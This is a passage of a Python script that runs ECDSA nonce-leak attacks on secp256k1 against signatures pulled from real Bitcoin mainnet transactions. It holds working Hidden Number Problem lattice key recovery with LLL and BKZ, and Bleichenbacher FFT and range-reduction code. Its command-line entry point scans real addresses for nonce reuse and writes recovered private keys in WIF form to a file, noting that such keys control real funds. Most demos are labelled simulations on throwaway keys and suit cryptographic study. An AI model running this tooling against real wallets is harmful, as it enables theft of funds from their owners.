        r=pmul(k,G)[0]%N; s=inv(k,N)*(z+r*d)%N
        a=k>>w                                   # side channel reveals the top `ell` bits of k
        t.append(r*inv(s,N)%N); u.append((z*inv(s,N)-a*B)%N)
    a0i=inv(t[0],N); al=[t[i]*a0i%N for i in range(m)]; be=[(u[i]-al[i]*u[0])%N for i in range(m)]
    dim=m+1; M=IntegerMatrix(dim,dim); M[0,0]=1
    for i in range(1,m): M[0,i]=al[i]
    for i in range(1,m): M[i,i]=N
    M[dim-1,0]=-(B//2)
    for i in range(1,m): M[dim-1,i]=be[i]-B//2
    M[dim-1,dim-1]=B
    LLL.reduction(M)
    def scan():
        for i in range(dim):
            row=[M[i,j] for j in range(dim)]
            for sg in (1,-1):
                k0=sg*row[0]+B//2
                if 0<=k0<B and pmul((k0-u[0])*a0i%N,G)==Q: return (k0-u[0])*a0i%N
        return None
    rec=scan()
    if rec is None:
        BKZ.reduction(M, BKZ.Param(block_size=20, max_loops=8)); rec=scan()
    if rec==d:
        print(f"  STEP 1  key pulled from the {ell}-bit leak alone: {hex(rec)}")
        print(f"          WIF {wif(rec)}")
        ok=(rfc6979(rec,zs[0])==rfc6979(d,zs[0]))
        print(f"  STEP 2  nonce determined from the recovered key via RFC 6979(d,z): reproduces "
              f"the wallet's nonce: {ok}")
        print(f"          -> deterministic means the key hands over every past & future nonce.")
        log_recovery('lattice', rec, k=rfc6979(rec,zs[0]), simulated=True,
                     leak=f'top {ell} bits of each nonce', signatures=m,
                     note='simulated what-if on a tx-derived throwaway key '
                          '(real on-chain sigs are clean RFC 6979)')
    else:
        print(f"  key not recovered at {ell}-bit/{m}-sig (raise m or ell).")

# --------------------------------------------------------------- DEMO: fft (SIM)
def demo_fft_sim(recs, kept_target=800, q_max=0, no_leak=False):
    print("\n--- DEMO: Bleichenbacher FFT per small subgroup + CRT, KEY-FIRST "
          "[deterministic RFC 6979, 1-bit leak, NO fault] ---")
    ver=[r for r in recs if r.get('verified') and r.get('scheme','ecdsa')=='ecdsa']
    # The wallet: a secp256k1 demo key derived from the ACTUAL records (the attacker
    # does NOT know it); its first signature's nonce is what we expose at the end.
    if ver:
        d=(ver[0]['z']%N) or 1
        z0=ver[0]['z']
        seed_material=ver[0]['txid']+":"+str(ver[0]['z'])
        real_zs=[r['z'] for r in ver]
    else:                                        # offline/no verified sigs: fixed demo key
        d=int.from_bytes(hashlib.sha256(b'fft-demo-key').digest(),'big')%(N-1)+1
        z0=int.from_bytes(hashlib.sha256(b'fft-demo-z').digest(),'big')
        seed_material='fft-demo'
        real_zs=[]
    pub=pmul(d,G)
    r0,_=sign(d,z0)                              # the wallet's first signature
    k0=rfc6979_nonce(d,z0)                       # ...whose nonce we expose at the end
    print(f"  secp256k1 demo key derived from the records (unknown to the attacker):")
    print(f"    d   = {hex(d)}")
    print(f"    pub = {compressed_pubkey(pub).hex()}")
    print(f"  ({len(real_zs)} real verified sig(s) drive the message stream; deterministic pads extend it.)")
    if no_leak:
        print(f"  CONTROL RUN: leak filter OFF - every nonce is kept, so the phases are")
        print(f"  incoherent (bias ~ 0) and NO spectral peak should survive. Wrong residues")
        print(f"  below are the expected outcome: the 1-bit filter IS the attack.")
    else:
        print(f"  Per small prime q, the key reduced mod q signs these hashes with CORRECT RFC 6979;")
        print(f"  a 1-bit side channel keeps only the sigs with k < q/2, and the FFT exposes")
        print(f"  d mod q as the spectral peak. CRT over the residues reassembles the full key.")

    def z_stream():                              # actual records first, then deterministic pads
        for z in real_zs: yield z
        i=0
        while True:
            yield int.from_bytes(hashlib.sha256(f"{seed_material}-fft-pad{i}".encode()).digest(),'big')
            i+=1

    qs_list=[]; prod=1; q=977                    # q=977 first; extend until prod > n,
    while (q<=q_max) if q_max else (prod < 1<<257):   # or cap q at --fft-q-max
        if is_prime(q): qs_list.append(q); prod*=q
        q+=2
    print(f"  {len(qs_list)} subgroups, q = {qs_list[0]} .. {qs_list[-1]} "
          f"(CRT product {prod.bit_length()} bits"
          + (" > 256):" if prod>N else " <= 256 - partial recovery only):"))

    residues=[]; n_bad=0
    for qi in qs_list:
        pi,gi=build_group_q(qi)
        xi=d%qi
        res,kept,zsc=fft_recover_residue(xi,(z%qi for z in z_stream()),qi,gi,pi,kept_target,
                                         leak=not no_leak)
        ok=pow(gi,res,pi)==pow(gi,xi,pi)
        print(f"    q={qi:5d}: d mod q = {res:4d}   ({kept} {'kept' if no_leak else 'leaked'} sigs, "
              f"peak {zsc:5.1f} sigma)  g^res == g^x: {ok}")
        if not ok:
            n_bad+=1
            if not no_leak:
                print("    (subgroup failed - raise kept_target)"); return
        residues.append(res)

    if no_leak:
        print(f"  CONTROL result: {n_bad}/{len(qs_list)} residues wrong "
              f"(chance alone gets ~1/q right). No leak, no signal: without the")
        print(f"  1-bit filter the FFT sees pure noise, and CRT on these residues is")
        print(f"  meaningless - so it is skipped. The filter is what creates the peak.")
        print("  Honest scaling note: toy 10-bit subgroups stand in for LadderLeak's range-reduced")
        print("  residues; on real secp256k1 a 1-bit break needs ~2^30-2^40 sigs (Aranha et al. 2020).")
        return

    d_hat,M=crt(residues,qs_list)
    print(f"  CRT over the {len(qs_list)} residues:")
    if M<=N:                                       # too few subgroups: key pinned only mod M
        print(f"  product M ({M.bit_length()} bits) < n: the key is pinned only mod M.")
        print(f"  recovered d mod M = {hex(d_hat)}   (== d mod M: {d_hat==d%M})")
        print(f"  the remaining ~{256-M.bit_length()} key bits stay unknown - too little to test")
        print(f"  the public key or derive the nonce. Add subgroups (raise --fft-q-max).")
        print("  Honest scaling note: toy 10-bit subgroups stand in for LadderLeak's range-reduced")
        print("  residues; on real secp256k1 a 1-bit break needs ~2^30-2^40 sigs (Aranha et al. 2020).")
        return
    print(f"  STEP 1  reconstructed secp256k1 key d' = {hex(d_hat)}")
    key_ok=(d_hat==d); pub_ok=(pmul(d_hat,G)==pub)
    print(f"          d' == d: {key_ok};   d'*G == the wallet's public key: {pub_ok}")
    if key_ok and pub_ok:
        k_hat=rfc6979_nonce(d_hat,z0)
        okk=(k_hat==k0) and (pmul(k_hat,G)[0]%N==r0)
        print(f"  STEP 2  nonce from the reconstructed key: RFC 6979(d', z_0) reproduces the")
        print(f"          wallet's nonce (k matches, r reproduced): {okk}")
        log_recovery('fft', d_hat, k=k_hat, simulated=True,
                     method=f'Bleichenbacher FFT x {len(qs_list)} subgroups '
                            f'(q {qs_list[0]}..{qs_list[-1]}) + CRT',
                     crt_product_bits=M.bit_length(),
                     leaked_signatures_per_subgroup=kept_target,
                     real_records_used=len(real_zs),
                     note='simulated what-if: residues gathered in toy subgroups, key '
                          'reassembled via CRT; real secp256k1 1-bit leaks need '
                          'LadderLeak-scale range reduction')
    else:
        print("  (CRT reconstruction failed - raise kept_target.)")
    print("  Honest scaling note: toy 10-bit subgroups stand in for LadderLeak's range-reduced")
    print("  residues; on real secp256k1 a 1-bit break needs ~2^30-2^40 sigs (Aranha et al. 2020).")

# --------------------------------------------------------------- DEMO: fft reduction (SIM)
def _bias(ks):
    """|E[exp(2pi i k/N)]| - the one-dimensional bias of a nonce multiset mod N."""
    return abs(np.mean(np.exp(2j*np.pi*np.array([float(int(k)%N)/N for k in ks]))))

def demo_part2(recs, M=1500, L=32):
    print("\n--- DEMO: Bleichenbacher range reduction on real secp256k1 [1-bit leak, NO fault] ---")
    # Sourced like demo_hnp/demo_lattice_sim: the real message hashes drive the
    # signing, and a throwaway demo key stands in for the (unknown) wallet key.
    fvalid=[r for r in recs if r.get('verified') and r.get('scheme','ecdsa')=='ecdsa']
    if not fvalid:
        print("  No verified ECDSA signatures to seed the demo."); return
    zs=[r['z'] for r in fvalid]
    i=0                                                # pad deterministically to what-if scale,
    while len(zs)<3*M:                                 # seeded from the actual record
        zs.append(int.from_bytes(
            hashlib.sha256(f"{fvalid[0]['txid']}:{zs[0]}-p2-pad{i}".encode()).digest(),'big')%N)
        i+=1
    priv=fvalid[0]['z']%N
    print(f"  Using the first verified signature's pubkey {fvalid[0]['pubkey'][:18]}..")
    print(f"  (priv key unknown to attacker, but we know it for the demo: {hex(priv)})")
    print(f"  What-if: this key signs {M} of these hashes with CORRECT RFC 6979 (no reuse, no")
    print(f"  fault); a 1-bit timing side channel keeps only the nonces whose top bit is 0.")

    # 1-bit side channel: keep RFC 6979 signatures whose (low-S) nonce top bit is 0
    t1=[]; k_full=[]
    for z in zs:
        k=rfc6979(priv,z); r=pmul(k,G)[0]%N; s=inv(k,N)*(z+r*priv)%N
        if s>N//2: s=N-s
        keff=inv(s,N)*(z+r*priv)%N
        if keff<N//2:                                # side channel: "short" nonce survives
            t1.append(r*inv(s,N)%N); k_full.append(keff)
        if len(t1)>=M: break
    if not t1:
        print("  1-bit filter kept no signatures - cannot run the reduction."); return
    b1=_bias(k_full)
    print(f"\n  1-bit leak (RFC 6979 + timing side channel): {len(t1)} usable sigs, "
          f"|bias| = {b1:.3f}  (theory 2/pi = {2/np.pi:.3f})")

    # sub-bit comparison: a biased RNG (not RFC 6979) landing in the low half 75% of the time
    random.seed(5); ks2=[(random.randrange(0,N//2) if random.random()<0.75 else random.randrange(N//2,N))
                          for _ in range(M)]
    b2=_bias(ks2)
    print(f"  sub-bit 75/25 (biased RNG):                  {M} sigs, "
          f"|bias| = {b2:.3f}  (~0.5x the 1-bit bias; needs ~{(b1/b2)**2:.0f}x more samples)")

    # Bleichenbacher reduction: sort by multiplier t, then PAIR OFF consecutive
    # samples and difference each pair. One round removes ~log2(n) bits from the
    # multiplier range, halves the sample count, and squares the bias. LOOP it
    # until the range is down to the FFT width L (or the samples run out).
    ts=[int(x) for x in t1]; ks=[int(x) for x in k_full]
    rng=max(ts).bit_length()
    print(f"\n  sort-and-difference reduction, looped to a {L}-bit range (one 2^{L} FFT):")
    print(f"    round  0: {len(ts):6d} samples, multiplier range {rng:3d} bits, |bias| {_bias(ks):.3f}")
    rnd=0
    while rng>L and len(ts)>=4:                        # stop before a round leaves <2 samples
        rnd+=1
        order=sorted(range(len(ts)), key=lambda j:ts[j])
        ts_s=[ts[j] for j in order]; ks_s=[ks[j] for j in order]
        half=len(ts_s)//2
        ts=[ts_s[2*j+1]-ts_s[2*j] for j in range(half)]        # pair gaps shrink the range...
        ks=[ks_s[2*j+1]-ks_s[2*j] for j in range(half)]        # ...and square the bias
        rng=max(ts).bit_length() if ts else 0
        print(f"    round {rnd:2d}: {len(ts):6d} samples, multiplier range {rng:3d} bits, "
              f"|bias| {_bias(ks):.3f}")
    done=rng<=L
    print(f"    -> {'reached' if done else 'STALLED at'} a {rng}-bit range after {rnd} rounds, "
          f"{len(ts)} samples left"
          + ("." if done else " - samples exhausted before the FFT width."))

    # honest extrapolation to the real signature budget
    print(f"\n  Each round removes ~log2(M) bits and SQUARES the bias, so the bias decays")
    print(f"  double-exponentially in the round count - which is why starting from only {M}")
    print(f"  samples stalls long before {L} bits:")
    for Me in (24, 30):
        rounds=int(np.ceil((256-L)/Me))
        print(f"    M = 2^{Me}/round -> ~{rounds} rounds -> surviving |bias| ~ {b1**(2**rounds):.1e}")
    print("  That collapse is why a 1-bit secp256k1 break is research-scale (~2^30-2^40 sigs +")
    print("  multi-collision reduction): Aranha et al., 'LadderLeak', ACM CCS 2020.")

# ----------------------------------------------------------------------------
# The attack: Hidden Number Problem via lattice reduction
# ----------------------------------------------------------------------------
def leaky_sign(priv, z, ell):
    """Produce a real signature and the side-channel leak: the top `ell` bits of
    the signature-consistent nonce. (We compute the effective nonce from the
    published low-S signature; for non-negated signatures it is the real RFC 6979
    nonce. A timing channel leaks the scalar's bit-length - we model it at the
    nonce level so the HNP bookkeeping is exact and transparent.)"""
    r, s = sign(priv, z)
    k_eff = inv(s, N) * (z + r * priv) % N       # nonce consistent with (r,s,z)
    top_bits = k_eff >> (256 - ell)              # <- the only thing the attacker learns about k
    return r, s, top_bits

def recover_key(pub, sigs, leaks, zs, ell, bkz_betas=()):
    """sigs=[(r,s)], leaks=[top_bits], zs=[z]. Returns recovered priv or None."""
    fl = _fpylll()
    if fl is None: return None
    IntegerMatrix, LLL, BKZ = fl
    m = len(sigs)
    w = 256 - ell; Bnd = 1 << w                   # unknown low part of each nonce < Bnd
    t = []; u = []
    for (r, s), a, z in zip(sigs, leaks, zs):
        t.append(r * inv(s, N) % N)
        u.append((z * inv(s, N) - a * Bnd) % N)   # fold in the known top bits
    # d-eliminated, centered HNP lattice (dimension m+1). Reference = signature 0.
    t0i = inv(t[0], N)
    alpha = [t[i] * t0i % N for i in range(m)]     # k_i - alpha_i*k_0 == beta_i (mod N)
    beta  = [(u[i] - alpha[i] * u[0]) % N for i in range(m)]
    dim = m + 1
    M = IntegerMatrix(dim, dim)
    M[0, 0] = 1
    for i in range(1, m): M[0, i] = alpha[i]
    for i in range(1, m): M[i, i] = N
    M[m, 0] = -(Bnd // 2)                          # center k_0 to [-B/2, B/2)
    for i in range(1, m): M[m, i] = beta[i] - Bnd // 2
    M[m, m] = Bnd
    LLL.reduction(M)
    def scan():
        for i in range(dim):
            row = [M[i, j] for j in range(dim)]
            for sg in (1, -1):
                k0 = sg * row[0] + Bnd // 2        # undo centering
                if 0 <= k0 < Bnd:
                    d = (k0 - u[0]) * t0i % N      # k_0 = u_0 + t_0*d  =>  d
                    if pmul(d, G) == pub: return d
        return None
    d = scan()
    if d is not None: return d
    for bs in bkz_betas:                           # escalate to BKZ for tighter leaks
        BKZ.reduction(M, BKZ.Param(block_size=bs, max_loops=10))
        d = scan()
        if d is not None: return d
    return None

# ----------------------------------------------------------------------------
def run(scenario, priv, pub, zs, ell, m, bkz_betas=(), seed=0):
    random.seed(seed)
    sigs = []; leaks = []
    for z in zs[:m]:                               # sign with the demo key, leak top bits
        r, s, a = leaky_sign(priv, z, ell)
        sigs.append((r, s)); leaks.append(a)
    t0 = time.time()
    rec = recover_key(pub, sigs, leaks, zs[:m], ell, bkz_betas)
    dt = time.time() - t0
    print(f"  [{scenario}] {ell}-bit leak/sig, {m} signatures, "
          f"lattice dim {m+1}  ->  {dt:5.1f}s")
    if rec:
        print(f"           RECOVERED private key: {hex(rec)}")
        print(f"           matches the throwaway demo key: {rec == priv}")
        log_recovery('hnp', rec, simulated=True, scenario=scenario,
                     leak_bits=ell, signatures=m,
                     note='simulated what-if on a tx-derived throwaway key '
                          '(real on-chain sigs are clean RFC 6979)')
    else:
        print(f"           not recovered (need more signatures or larger BKZ block)")
    return rec

def demo_hnp(recs):
    print("\n--- DEMO: HNP lattice, KEY-FIRST [deterministic RFC 6979, bit-leak, NO fault] ---")
    if _fpylll() is None:
        print("  (needs fpylll: pip install fpylll)"); return
    fvalid = [r for r in recs if r.get('verified') and r.get('scheme','ecdsa')=='ecdsa']
    if not fvalid:
        print("  No verified ECDSA signatures to seed the demo."); return
    # The on-chain signatures are clean RFC 6979 - unattackable. So: a throwaway demo
    # key derived from the records signs the records' actual message hashes (padded
    # deterministically when the tx is thin), and the lattice attacks THAT what-if leak.
    priv = (fvalid[0]['z'] % N) or 1
    pub = pmul(priv, G)
    zs = [r['z'] for r in fvalid]
    i = 0
    while len(zs) < 40:
        zs.append(int.from_bytes(
            hashlib.sha256(f"{fvalid[0]['txid']}-hnp-pad{i}".encode()).digest(), 'big') % N)
        i += 1
    print(f"  {len(fvalid)} real verified sig(s) drive the message stream (padded to {len(zs)});")
    print(f"  throwaway demo key derived from the records (the on-chain key stays unknown).")
    for ell in (1, 2, 4, 8):
        for m in (10, 20, 40):
            run(f"{ell}-bit/{m}-sig", priv, pub, zs, ell, m)

from hnp_scaled_attack import is_prime, next_prime

def build_group_q(q):
    """Smallest p = k*q + 1 prime and a generator g of the order-q subgroup."""
    k=2
    while not is_prime(k*q+1): k+=2
    p=k*q+1; h=2
    while (g:=pow(h,(p-1)//q,p))==1: h+=1
    return p, g

def crt(residues, moduli):
    """CRT for pairwise-coprime moduli; returns (x mod M, M)."""
    M=1
    for q in moduli: M*=q
    x=0
    for r,q in zip(residues,moduli):
        Mi=M//q; x=(x+r*Mi*pow(Mi,-1,q))%M
    return x, M

def fft_recover_residue(x, z_vals, q, g, p, kept_target, leak=True):
    """Bleichenbacher FFT in an order-q subgroup under a 1-bit nonce leak.
    S(d') = sum_i exp(2*pi*i*(u_i + t_i*d')/q) is exactly the inverse DFT of
    W[t] = sum_{i: t_i = t} exp(2*pi*i*u_i/q). At d' = x every kept nonce is
    < q/2, so the phases add coherently (|bias| = 2/pi) and the peak IS d mod q.
    leak=False keeps ALL nonces (control): the bias vanishes and so does the peak."""
    W=np.zeros(q, dtype=np.complex128)
    kept=0
    for z in z_vals:
        k=rfc6979_q(x, z, q)                     # genuine deterministic nonce
        if leak and k>=q//2: continue            # 1-bit side channel: top bit must be 0
        r=pow(g,k,p)%q
        s=pow(k,-1,q)*(z+x*r)%q
        if s==0: continue                        # non-invertible s: a wallet would renonce
        si=pow(s,-1,q)
        W[r*si%q]+=np.exp(2j*np.pi*(z*si%q)/q)
        kept+=1
        if kept>=kept_target: break
    b=np.abs(np.fft.ifft(W))*q                   # undo the IFFT's 1/q so b[pk] ~ (2/pi)*kept
    pk=int(np.argmax(b))
    zscore=(b[pk]-b.mean())/(b.std() or 1e-12)
    return pk, kept, zscore

# --------------------------------------------------------------- main
def main():
    ap=argparse.ArgumentParser(description="Run leaky-nonce demos on real Bitcoin transactions.")
    ap.add_argument("txids", nargs="*", help="transaction id(s)")
    ap.add_argument("--address", help="scan this address's full tx history for reuse")
    ap.add_argument("--demo", default="reuse", choices=["hnp","reuse","lattice","fft","part2","all"])
    ap.add_argument("--api", default="blockstream",
                    help="esplora API: a name ("+", ".join(ESPLORA_APIS)+") or a full base URL "
                         "(mainnet names auto-fail-over to the others)")
    ap.add_argument("--file", help="offline: a saved esplora tx JSON file (with txids given for ids)")
    ap.add_argument("--max-txs", type=int, default=100,
                    help="cap on how many transactions to fetch (default 100)")
    ap.add_argument("--out", default="recovered_keys.json",
                    help="JSON file for recovered keys/nonces (default recovered_keys.json; "
                         "written only when a demo actually recovers something)")
    ap.add_argument("--kept", type=int, default=800,
                    help="fft demo: leaked (top-bit-0) signatures kept per subgroup (default 800; "
                         "lower it to find the attack's noise margin)")
    ap.add_argument("--fft-q-max", type=int, default=0,
                    help="fft demo: cap subgroup primes at this value (default 0 = auto: extend "
                         "until the CRT product exceeds the secp256k1 group order)")
    ap.add_argument("--no-leak", action="store_true",
                    help="fft demo CONTROL: disable the 1-bit nonce filter (keep every sig). "
                         "The spectral peak should vanish - wrong residues are the expected result")
    args=ap.parse_args()

    bases=resolve_apis(args.api)
    recs=[]
    txids=list(args.txids)
    if args.address:
        print(f"Fetching up to {args.max_txs} txs for {args.address} (via {bases[0]}) ...")
        txids+=fetch_address_txids(args.address, bases, limit=args.max_txs)
    if len(txids)>args.max_txs:
        print(f"  (capping {len(txids)} transactions to --max-txs={args.max_txs})")
        txids=txids[:args.max_txs]
    if args.file:
        with open(args.file) as f: recs+=extract(json.load(f))
    for txid in txids:
        try:
            recs+=extract(fetch_tx(txid, bases))
        except Exception as e:
            print(f"  [{txid[:12]}..] fetch/parse failed: {e}")
    if not recs:
        print("No signatures extracted. Give a txid or --address (and ensure network access)."); return

    print(f"\nExtracted {len(recs)} input(s):")
    for r in recs:
        if r.get('verified') is not None:
            print(f"  {r['txid'][:12]}..#{r['vin']} [{r['type']}] "
                  f"pub {r['pubkey'][:16]}.. z={hex(r['z'])[:12]}.. "
                  f"{'verified' if r['verified'] else 'NOT VERIFIED'}"
                  + (f"  {r['note']}" if 'note' in r else ""))
        else:
            print(f"  {r['txid'][:12]}..#{r['vin']} [{r['type']}] {r.get('status','')}")

    if args.demo in ("hnp","all"): demo_hnp(recs)
    if args.demo in ("reuse","all"): demo_reuse(recs)
    if args.demo in ("lattice","all"): demo_lattice_sim(recs)
    if args.demo in ("fft","all"): demo_fft_sim(recs, kept_target=args.kept,
                                                q_max=args.fft_q_max, no_leak=args.no_leak)
    if args.demo in ("part2","all"): demo_part2(recs)

    if RECOVERIES:
        with open(args.out,'w') as f:
            json.dump({'network':'mainnet','recoveries':RECOVERIES}, f, indent=2)
        print(f"\nSaved {len(RECOVERIES)} recovered key record(s) -> {args.out}")
        print("  (WARNING: a recovered mainnet key controls real funds - keep this file safe.)")

if __name__=="__main__":
    main()
